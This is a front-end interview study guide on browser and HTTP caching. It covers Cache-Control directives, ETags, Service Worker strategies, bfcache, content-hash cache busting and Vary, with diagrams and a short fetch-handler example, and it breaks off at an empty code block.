- **`Cache-Control`** — the header that dictates cacheability: `max-age`, `no-cache`, `no-store`, `immutable`, `public`/`private`.
- **`max-age`** — seconds a response stays *fresh* (usable with no network at all).
- **`no-cache`** — store it, but always revalidate before use (not "don't cache").
- **`no-store`** — never write it to any cache.
- **`immutable`** — promise it will never change; skip revalidation entirely.
- **`ETag` / `If-None-Match`** — content validator enabling a **304 Not Modified** revalidation.
- **Memory vs disk cache** — RAM (fast, cleared on tab close) vs persistent disk storage.
- **Service Worker cache (Cache API)** — programmable cache you populate and serve from in JS.
- **bfcache** — a full in-memory snapshot of a page for instant back/forward restoration.
- **Cache busting** — forcing a re-fetch by changing the URL (usually a content hash in the filename).
- **Cache invalidation** — the hard problem of ensuring users stop getting a stale cached copy.

**Why interviewers ask this**

Caching is where "make it fast" meets "and still correct," and the tension between the two is a senior signal. Anyone can set `max-age`; the interviewer wants to know if you understand that `no-cache` doesn't mean "don't cache," that a 304 still costs a round trip, and that the reason you can safely cache JS *forever* is content hashing on the HTML that references it. The classic Phil Karlton line — "there are only two hard things in computer science: cache invalidation and naming things" — is the whole point: candidates who can explain the **content-hash strategy** have solved invalidation by design rather than by cache-clearing hacks. Service Workers and bfcache probe whether you know the modern toolbox for offline and instant navigation, and whether you know the *footguns* (a bad Service Worker can serve stale code indefinitely; `unload` handlers silently disable bfcache).

**Common confusions**

- "`no-cache` means don't cache" — it means *store but revalidate every time*. `no-store` is the one that means don't cache.
- "A 304 is free" — it's a full round trip; only `max-age` freshness avoids the network entirely.
- "Cache invalidation means clearing the cache" — the *good* answer is to never need to: change the URL (content hash) so old and new coexist.
- "Service Workers make everything faster" — a misconfigured SW can trap users on stale JS; it needs a real update strategy.
- "bfcache is just the HTTP cache" — no, it's a snapshot of the *entire live page* (DOM, JS heap, scroll position), restored without re-running anything.
- "Hard refresh proves my cache config" — Ctrl+Shift+R bypasses caches; test with normal navigation.

**What follows from this topic**

The `Cache-Control`/`ETag` mechanics here are the payoff of the headers introduced in **HTTP & Networking**. Content-hash cache busting is produced by the **bundler** (cross-ref Architecture & Tooling) and is a core tactic in **Web Performance — Loading** for making repeat visits instant. The Service Worker cache connects to **Web APIs** (Service Workers as a network proxy) and to **Rendering Strategies** (offline-first PWAs). Caching cuts *repeat-visit* load time; the loading topic cuts *first-visit* load time — together they're the two halves of a fast site.

### Q1. Walk through the browser's HTTP cache decision for a repeat request.

When the browser is about to fetch a URL it already has cached, it runs a freshness check:

```
Is a cached entry present?
  no  → fetch from network (200)
  yes → is it still FRESH? (within max-age / not past Expires)
          yes → serve from cache, NO network request  (fastest)
          no  → is there a validator? (ETag / Last-Modified)
                  yes → send conditional request (If-None-Match)
                          server: 304 → reuse cached body (cheap, but 1 RTT)
                          server: 200 → download new body
                  no  → full fetch (200)
```

Two distinct wins hide in here:
- **Fresh hit** — the response's `max-age` hasn't elapsed, so the browser serves the cached copy with **zero network activity**. This is the gold standard; DevTools shows "(memory cache)" or "(disk cache)."
- **Revalidation hit (304)** — the response is stale but has an `ETag`, so the browser asks "still valid?" and gets a small 304 back. Saves the download but still pays a round trip.

The design goal is to maximize *fresh* hits for things that don't change (via long `max-age` + content hashing) and fall back to cheap revalidation only for things that might (the HTML).

### Q2. Explain each `Cache-Control` directive a front-end engineer sets.

```http
Cache-Control: max-age=31536000, immutable   // hashed static asset
Cache-Control: no-cache                        // HTML shell
Cache-Control: no-store                        // sensitive/user data
Cache-Control: private, max-age=0, must-revalidate
```

- **`max-age=<seconds>`** — how long the response is *fresh* (served with no network). `31536000` = one year, the standard for immutable assets.
- **`no-cache`** — **store it, but revalidate every time** before serving. The most-misunderstood directive: it does *not* mean "don't cache." Perfect for HTML — you keep a copy but always check for a new version via ETag.
- **`no-store`** — never write it to any cache at all. For sensitive or highly dynamic responses (banking pages, personalized API data).
- **`immutable`** — tells the browser the content will *never* change within its freshness lifetime, so it shouldn't even revalidate on reload. Pair with a content hash and a long `max-age`.
- **`public`** — any cache (including shared CDN/proxy) may store it. **`private`** — only the browser, not shared caches (for user-specific responses).
- **`must-revalidate`** — once stale, the cache *must* revalidate and not serve stale on error.

The two-tier pattern: hashed static assets get `max-age=31536000, immutable`; the HTML that references them gets `no-cache` (or a very short max-age) so new hashes are always discovered.

### Q3. What's the difference between the memory cache and the disk cache?

Both are parts of the browser's HTTP cache, differing in storage medium and lifetime:

- **Memory cache** — held in **RAM**. Extremely fast (no I/O), but scoped to the current page/session and cleared when the tab closes. The browser uses it for resources reused *within the same page load* — e.g. an image referenced twice, or assets fetched moments ago. DevTools shows "(memory cache)."
- **Disk cache** — persisted to the **filesystem**. Slower than RAM but survives tab and browser restarts, so it serves repeat *visits* days later. DevTools shows "(disk cache)."

You don't control which tier the browser picks — it's a heuristic based on size, frequency, and memory pressure (large or rarely-used items lean disk; small hot items lean memory). What you control is *whether the resource is cacheable at all* (via `Cache-Control`) and its freshness window. The practical takeaway: "(memory cache)" in the waterfall means a same-session re-hit; "(disk cache)" means the persistence across visits that your `max-age` bought you is working.

### Q4. What is a Service Worker cache and how does it differ from the HTTP cache?

A **Service Worker** is a script that sits between your page and the network as a programmable proxy. It can intercept every `fetch` and decide how to respond — including from the **Cache API**, a storage area you populate and read entirely in JavaScript.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 240" role="img" aria-label="The page's fetch goes to the service worker, which answers from its cache or goes to the network" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">A service worker sits before the network</text>
  <rect x="14" y="84" width="74" height="40" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="51.0" y="108.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Page</text>
  <rect x="142" y="78" width="112" height="52" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="198.0" y="108.2" text-anchor="middle" font-size="12" font-weight="600" fill="currentColor">Service worker</text>
  <rect x="302" y="40" width="86" height="36" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="345.0" y="62.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Cache API</text>
  <rect x="302" y="132" width="86" height="36" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="345.0" y="154.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Network</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="95.0,104.0 135.0,104.0"/>
  <path d="M142.0,104.0L135.0,108.0L135.0,100.0Z" fill="currentColor" fill-opacity=".75"/>
  <path d="M88.0,104.0L95.0,100.0L95.0,108.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="115" y="96" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">fetch</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="198.0,71.0 198.0,58.0 295.0,58.0"/>
  <path d="M302.0,58.0L295.0,62.0L295.0,54.0Z" fill="currentColor" fill-opacity=".75"/>
  <path d="M198.0,78.0L194.0,71.0L202.0,71.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="250" y="50" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">hit</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="198.0,137.0 198.0,150.0 295.0,150.0"/>
  <path d="M302.0,150.0L295.0,154.0L295.0,146.0Z" fill="currentColor" fill-opacity=".75"/>
  <path d="M198.0,130.0L202.0,137.0L194.0,137.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="250" y="166" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">miss</text>
  <text x="14" y="50" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">Your code picks:</text>
  <text x="14" y="66" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">here, cache-first</text>
  <text x="200" y="215" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">A hit needs no network, so the app can work offline.</text>
  <text x="200" y="232" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">With no update plan it can serve old code indefinitely.</text>
</svg>
```

Differences from the HTTP cache:
- **Programmable, not header-driven.** The HTTP cache obeys `Cache-Control` automatically; the Service Worker cache is *whatever you code* — you choose what to store, when to update, and how to match requests.
- **Enables true offline.** Because the SW answers `fetch` events, a cached app can load with no network at all — the basis of PWAs.
- **Explicit lifecycle.** You precache assets on `install`, clean old caches on `activate`, and serve on `fetch`.

```javascript
self.addEventListener('fetch', (event) => {
  event.respondWith(
    caches.match(event.request).then((cached) =>
      cached || fetch(event.request)   // cache-first strategy
    )
  );
});
```

The power comes with a footgun: a Service Worker can serve stale code *indefinitely* if you don't implement an update strategy, because it answers before the network. Cross-ref Web APIs for the SW lifecycle; the strategies come next.

### Q5. Compare cache-first, network-first, and stale-while-revalidate.

These are the three Service Worker caching strategies; each trades freshness against speed differently.

| Strategy | Serves from | Freshness | Best for |
|---|---|---|---|
| **Cache-first** | Cache, network only on miss | Can be stale | Hashed static assets, fonts, offline shell |
| **Network-first** | Network, cache only on failure | Always fresh if online | API data, HTML you want current |
| **Stale-while-revalidate** | Cache immediately, update in background | Stale now, fresh next time | Avatars, semi-dynamic content |

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 278" role="img" aria-label="Cache-first, network-first and stale-while-revalidate, showing what is asked first and second" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Three service worker strategies</text>
  <text x="14" y="40" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Cache-first</text>
  <rect x="14" y="48" width="62" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="45.0" y="66.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Page</text>
  <rect x="134" y="48" width="82" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="175.0" y="66.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Cache</text>
  <rect x="306" y="48" width="82" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="347.0" y="66.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Network</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="134.0,62.0 83.0,62.0"/>
  <path d="M76.0,62.0L83.0,58.0L83.0,66.0Z" fill="var(--accent)"/>
  <text x="261" y="56" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">on a miss</text>
  <text x="14" y="93" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">Fastest. Safe for files with a hash in the name.</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="216.0,62.0 299.0,62.0"/>
  <path d="M306.0,62.0L299.0,66.0L299.0,58.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="14" y="120" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Network-first</text>
  <rect x="14" y="128" width="62" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="45.0" y="146.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Page</text>
  <rect x="134" y="128" width="82" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="175.0" y="146.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Network</text>
  <rect x="306" y="128" width="82" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="347.0" y="146.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Cache</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="134.0,142.0 83.0,142.0"/>
  <path d="M76.0,142.0L83.0,138.0L83.0,146.0Z" fill="var(--accent)"/>
  <text x="261" y="136" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">on failure</text>
  <text x="14" y="173" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">Fresh when online. Pays a round trip each time.</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="216.0,142.0 299.0,142.0"/>
  <path d="M306.0,142.0L299.0,146.0L299.0,138.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="14" y="200" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Stale-while-revalidate</text>
  <rect x="14" y="208" width="62" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="45.0" y="226.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Page</text>
  <rect x="134" y="208" width="82" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="175.0" y="226.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Cache</text>
  <rect x="306" y="208" width="82" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="347.0" y="226.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Network</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="134.0,222.0 83.0,222.0"/>
  <path d="M76.0,222.0L83.0,218.0L83.0,226.0Z" fill="var(--accent)"/>
  <text x="261" y="216" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">refresh</text>
  <text x="14" y="253" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">Instant now, and fresh next time.</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="306.0,222.0 223.0,222.0"/>
  <path d="M216.0,222.0L223.0,218.0L223.0,226.0Z" fill="currentColor" fill-opacity=".75"/>
</svg>
```

- **Cache-first** — check cache, use it if present, only hit the network on a miss. Fastest and offline-capable, but risks staleness — only safe when the URL changes on content change (content hashing) or staleness is acceptable.
- **Network-first** — try the network, fall back to cache if offline/slow. Always current when connected; gives offline resilience without staleness. Costs a network round trip on every request.
- **Stale-while-revalidate** — serve the cached copy *instantly* for speed, and simultaneously fetch a fresh copy in the background to update the cache for *next* time. Best perceived performance for content that can be a version behind. This is also the semantic behind the `stale-while-revalidate` `Cache-Control` directive and the data-fetching pattern (cross-ref State & Data Fetching).

Rule of thumb: cache-first for immutable assets, network-first for critical live data, stale-while-revalidate for the comfortable middle.

### Q6. What is the back/forward cache (bfcache) and what disqualifies a page from it?

The **bfcache** stores a complete **in-memory snapshot** of a page — the full DOM, the JavaScript heap, scroll position, even in-progress state — when the user navigates away. On back/forward it *restores* that snapshot instantly, without re-fetching, re-parsing, or re-executing anything. Navigation feels immediate (near-zero LCP) instead of a full reload.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 256" role="img" aria-label="The HTTP cache stores separate responses that must be parsed and run again, the bfcache stores the whole living page" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">HTTP cache and bfcache keep different things</text>
  <text x="14" y="42" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">HTTP cache: separate responses</text>
  <rect x="14" y="52" width="56" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="42.0" y="73.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">HTML</text>
  <rect x="76" y="52" width="56" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="104.0" y="73.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">CSS</text>
  <rect x="138" y="52" width="56" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="166.0" y="73.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">JS</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="194.0,69.0 221.0,69.0"/>
  <path d="M228.0,69.0L221.0,73.0L221.0,65.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="228" y="52" width="160" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="308.0" y="73.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">parse, run, paint again</text>
  <text x="14" y="124" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">bfcache: the whole page, frozen in memory</text>
  <rect x="14" y="134" width="208" height="58" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <rect x="22" y="146" width="48" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="46.0" y="167.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">DOM</text>
  <rect x="76" y="146" width="66" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="109.0" y="167.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">JS heap</text>
  <rect x="148" y="146" width="66" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="181.0" y="167.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">scroll</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="222.0,163.0 257.0,163.0"/>
  <path d="M264.0,163.0L257.0,167.0L257.0,159.0Z" fill="var(--accent)"/>
  <rect x="264" y="146" width="124" height="34" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="326.0" y="167.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">back: restored</text>
  <text x="200" y="231" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">An unload listener is the most common way to lose it.</text>
  <text x="200" y="248" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Use pagehide or visibilitychange instead.</text>
</svg>
```

It's not the HTTP cache: the HTTP cache stores individual *responses*; bfcache freezes the entire *living page*.

Common **disqualifiers** (things that force a full reload instead):
- An **`unload` event listener** — the single most common killer. Use `pagehide`/`visibilitychange` instead.
- `Cache-Control: no-store` on the main document.
- An open `IndexedDB` transaction or in-flight `fetch`/connection at navigation time.
- Certain `Cache-Control: no-cache` + permission/feature combinations, or pages with open WebSockets in some browsers.

To keep bfcache working: drop `unload` handlers, avoid `no-store` on documents that don't need it, and **test with the DevTools bfcache tester** (Application → Back/forward cache). Restoring correctly also means handling the `pageshow` event with `event.persisted === true` to refresh anything time-sensitive (e.g. re-check auth) since your JS didn't re-run.

### Q7. Explain cache busting with content-hash filenames and why it solves invalidation.

**Cache busting** is forcing the browser to fetch a new version by changing the resource's URL. The clean way is to embed a **hash of the file's contents** in its filename at build time:

```
app.js         →  app.a1b2c3d4.js
styles.css     →  styles.9f8e7d6c.css
```

The bundler (webpack/Vite/Rollup — cross-ref Architecture & Tooling) computes the hash and rewrites every reference in the HTML to point at the hashed name.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 262" role="img" aria-label="New HTML points at a new app file name while the unchanged stylesheet keeps its name and stays cached" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">A deploy that changes only app.js</text>
  <text x="14" y="42" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Before the deploy</text>
  <rect x="14" y="70" width="92" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="60.0" y="89.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">index.html</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="106.0,85.0 124.0,85.0 124.0,65.0 139.0,65.0"/>
  <path d="M146.0,65.0L139.0,69.0L139.0,61.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="106.0,85.0 124.0,85.0 124.0,105.0 139.0,105.0"/>
  <path d="M146.0,105.0L139.0,109.0L139.0,101.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="146" y="90" width="152" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="222.0" y="109.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">styles.9f8e7d6c.css</text>
  <text x="14" y="138" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">After: the HTML is checked again (no-cache)</text>
  <rect x="14" y="166" width="92" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="60.0" y="185.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">index.html</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="106.0,181.0 124.0,181.0 124.0,161.0 139.0,161.0"/>
  <path d="M146.0,161.0L139.0,165.0L139.0,157.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="106.0,181.0 124.0,181.0 124.0,201.0 139.0,201.0"/>
  <path d="M146.0,201.0L139.0,205.0L139.0,197.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="146" y="186" width="152" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="222.0" y="205.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">styles.9f8e7d6c.css</text>
  <rect x="146" y="50" width="152" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="222.0" y="69.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">app.a1b2c3d4.js</text>
  <rect x="146" y="146" width="152" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="222.0" y="165.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">app.[new hash].js</text>
  <text x="306" y="165" text-anchor="start" font-size="11.5" fill="var(--accent)">never seen:</text>
  <text x="306" y="180" text-anchor="start" font-size="11.5" fill="var(--accent)">downloaded</text>
  <text x="306" y="205" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">same name:</text>
  <text x="306" y="220" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">from cache</text>
  <text x="200" y="254" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Nothing is invalidated. A change is a new name.</text>
</svg>
```

Why this *solves* invalidation rather than managing it:
- The filename **is** the cache key. Identical content → identical hash → identical URL → served from cache forever (`max-age=31536000, immutable`). Zero revalidation, zero staleness risk.
- A single changed byte → new hash → new URL → the browser has never seen it → guaranteed fresh fetch. There's nothing to *invalidate* — old and new versions have different names and coexist safely.
- The only file that must stay short-lived is the **HTML**, served `no-cache`, because it's what maps the stable logical asset to its current hashed URL. Fetch fresh HTML → learn the new hashes → fetch only the changed chunks.

This is the answer to "cache invalidation is hard": don't invalidate, rename. It also makes deploys atomic — users mid-session keep loading their old chunks (still cached under old names) instead of hitting 404s.

### Q8. `no-cache` versus `no-store` versus `max-age=0` — what's the real difference?

These are constantly confused. Concretely:

- **`no-store`** — the browser must **never write the response to any cache**. Every request goes to the network. Use for sensitive/personal data you don't want on disk.
- **`no-cache`** — the browser **may store** the response but must **revalidate with the server before every use** (via ETag/conditional request). If the server returns 304, the cached copy is reused. So it *does* cache — it just never serves without checking. Ideal for HTML.
- **`max-age=0`** — the response is cached but immediately stale, so it behaves much like `no-cache` (revalidate before use). Often paired with `must-revalidate`.

The killer distinction: **`no-cache` still lets you benefit from a 304** (empty-body revalidation — you skip the download), while **`no-store` re-downloads the full body every time** because nothing was kept. So for an HTML document that changes occasionally, `no-cache` is *faster* than `no-store` (cheap revalidation vs full re-fetch) while staying just as fresh. Reach for `no-store` only when you genuinely must not persist the bytes.

### Q9. How much does caching cut repeat-visit load time, and why?

Dramatically — often the difference between a 2-second first visit and a sub-200ms repeat visit. The mechanism:

On a **first visit**, everything is a cold fetch: HTML, CSS, JS, fonts, images — each paying network transfer, and the JS additionally paying parse/compile. This is your LCP-dominated first-load story (cross-ref Web Performance — Loading).

On a **repeat visit** with good caching:
- All content-hashed static assets (the bulk of the bytes — JS/CSS/fonts) are served **from disk cache with zero network requests** because they're `immutable` and unchanged. That erases most transfer time.
- Only the **HTML** is re-fetched (`no-cache`), and often that's a cheap 304 or a tiny document.
- If a **Service Worker** precached the app shell, even the HTML can come from cache — instant first paint, offline-capable.
- Back/forward navigations hit the **bfcache** for a near-instant restore with no work at all.

So caching mostly removes the *network transfer* cost on repeat visits; the remaining cost is parse/execute of the JS (which HTTP caching doesn't skip — the browser still runs it). That's why reducing *bundle size* matters even with perfect caching, and why V8 code caching exists to speed re-parse. The headline: caching turns the expensive first visit into a cheap repeat visit, which is why it's the highest-leverage repeat-performance lever.

### Q10. Your users are stuck on an old version of the app after a deploy. Diagnose.

This is a caching-gone-wrong classic. Work the gates from most to least likely:

1. **The HTML is being cached.** If `index.html` was served with a long `max-age` (or no `Cache-Control` and a heuristic kicked in), users hold a stale HTML that references *old* hashed asset URLs — so they never learn the new hashes. **Fix:** serve HTML `no-cache` (or very short max-age). This is the #1 cause.
2. **A Service Worker is serving stale assets.** A cache-first SW without an update strategy will answer from its old cache forever. **Fix:** implement `install`→`activate` cache versioning, call `skipWaiting()`/`clients.claim()`, and clean old caches on activate. Users may need one more navigation for the new SW to take control.
3. **A CDN/proxy is caching the HTML** (`public`) and hasn't been purged. **Fix:** purge the CDN on deploy, or mark HTML `private`/short-lived.
4. **Immutable assets cached correctly but referenced by stale HTML** — same root cause as #1; the assets are fine, the pointer is stale.

The preventive design is the two-tier policy: `immutable` hashed assets + `no-cache` HTML, plus a Service Worker update strategy if you have one. The tell that it's #1 vs #2: if a hard refresh fixes it but normal reload doesn't and there's no SW → HTML caching; if even the SW keeps serving old code → SW update strategy.

### Q11. Why is "cache invalidation" considered one of the hard problems, and how do modern front ends sidestep it?

It's hard because **correctness and performance directly conflict**: aggressive caching makes things fast but risks serving stale data; conservative caching is always fresh but slow. And you can't reliably *reach into* every user's browser to clear a cache after you've told it to keep something. Get it wrong in either direction — stale bug fixes that never reach users, or cached-forever assets you can't update.

Modern front ends **sidestep invalidation instead of solving it**:
- **Content-hash filenames** (see Q7) make the URL a function of the content, so a change is a *new resource*, not a mutation of an old one. Nothing needs invalidating — old and new coexist.
- **The short-lived HTML** is the single point of coordination: it's the only thing revalidated, and it hands out the current hashes.
- **ETags** provide cheap revalidation for the things that genuinely can change at the same URL (the HTML, API responses).
- **Service Worker cache versioning** names each cache generation (`cache-v3`) and deletes old ones on activate.

The senior framing: the best cache invalidation strategy is one where you *never invalidate* — you rename. That converts an unsolvable distributed-state problem into a build-time naming convention.

### Q12. How do you cache API responses correctly without serving stale user data?

API responses are trickier than static assets because they're often user-specific and change frequently. The tools:

- **`Cache-Control: private`** — critical for personalized data, so shared CDN/proxy caches never store one user's data and serve it to another. Combine with `no-cache` or a short `max-age`.
- **`ETag` + revalidation** — for data that changes occasionally, let the browser revalidate cheaply and get 304s when unchanged.
- **`stale-while-revalidate`** — a `Cache-Control` directive (and the data-library pattern) that serves the cached response instantly while fetching a fresh one in the background — great perceived speed for data that tolerates being a moment behind.
- **`no-store`** — for truly sensitive responses (account balances, tokens) that must never persist.

At the application layer, a data library (SWR/React Query, only as examples — cross-ref State & Data Fetching) adds an in-memory cache with **dedup**, **background revalidation**, and **explicit invalidation on mutation** (after a POST, invalidate the affected query so the next read refetches). That's a *client-state* cache above the HTTP cache, giving you invalidation control the HTTP cache can't — you invalidate by key when you know the data changed, rather than guessing with time-based headers. The rule: `private` + short/`no-cache` at the HTTP layer, key-based invalidation at the app layer, `no-store` for secrets.

### Q13. What does `Vary` do and why can it wreck your cache hit rate?

The **`Vary`** response header tells caches that the response depends on specific *request* headers, so a cached entry is only reused when those headers match.

```http
Vary: Accept-Encoding
```

This is *correct* usage: a gzip response and a brotli response of the same URL are different, keyed by `Accept-Encoding`. Fine — there are only a few encoding values.

Where it wrecks things: **`Vary: User-Agent`** or **`Vary: Cookie`**. `User-Agent` has thousands of distinct values, so the cache stores a separate copy per browser string and almost never gets a hit — you've effectively disabled caching. `Vary: Cookie` fragments the cache per unique cookie, which for logged-in users means one entry each — again near-zero shared-cache hit rate.

```svg
